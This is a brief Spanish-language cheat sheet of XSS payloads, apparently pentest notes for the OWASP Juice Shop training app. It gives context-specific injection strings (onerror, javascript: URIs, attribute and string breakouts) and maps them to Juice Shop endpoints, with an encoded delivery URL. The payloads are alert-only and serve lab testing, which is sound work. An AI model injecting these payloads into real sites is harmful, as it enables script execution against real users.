# Payloads — xss

> **Resuelto y verificado en v20.5.0:** `Projects/juice-shop/findings/03-xss-dom.md`.
> El resto de payloads de esta página no se ha ejecutado.

Primero un marcador inocuo; luego el payload **según el contexto**. Solo `alert`.

| Contexto | Payload |
|---|---|
| Marcador | `csxss123<b>x</b>` |
| HTML vía `innerHTML` | `<iframe src="javascript:alert(`xss`)">` |
| HTML vía `innerHTML` | `<img src=x onerror=alert(1)>` |
| Atributo con comilla doble | `" autofocus onfocus=alert(1) x="` |
| Cadena JS | `';alert(1)//` |
| URL (`href`) | `javascript:alert(1)` |

`<script>` insertado mediante `innerHTML` no se ejecuta: usa un manejador de evento.

## Juice Shop
| Vector | Entrega | Docker |
|---|---|---|
| DOM XSS en búsqueda | `/#/search?q=<payload codificado>` | Sí |
| Reflejado en seguimiento | `/#/track-result?id=<payload>` | No |
| Cabecera `True-Client-IP` → última IP | `GET /rest/saveLoginIp` | No |
| Email de usuario en panel admin | `POST /api/Users` | No |
| Comentario de feedback | `POST /api/Feedbacks` | No |
| Descripción de producto | `PUT /api/Products/:id` | No |

"No" = reto con `disabledEnv: Docker`: el servidor sanea la entrada en ese despliegue.

```
http://localhost:3000/#/search?q=%3Ciframe%20src%3D%22javascript%3Aalert(%60xss%60)%22%3E
```

`curl` no confirma DOM XSS: el fragmento `#` no llega al servidor. Hace falta
navegador y captura de la ejecución.

Fuentes: PortSwigger XSS cheat sheet, PayloadsAllTheThings (XSS Injection).
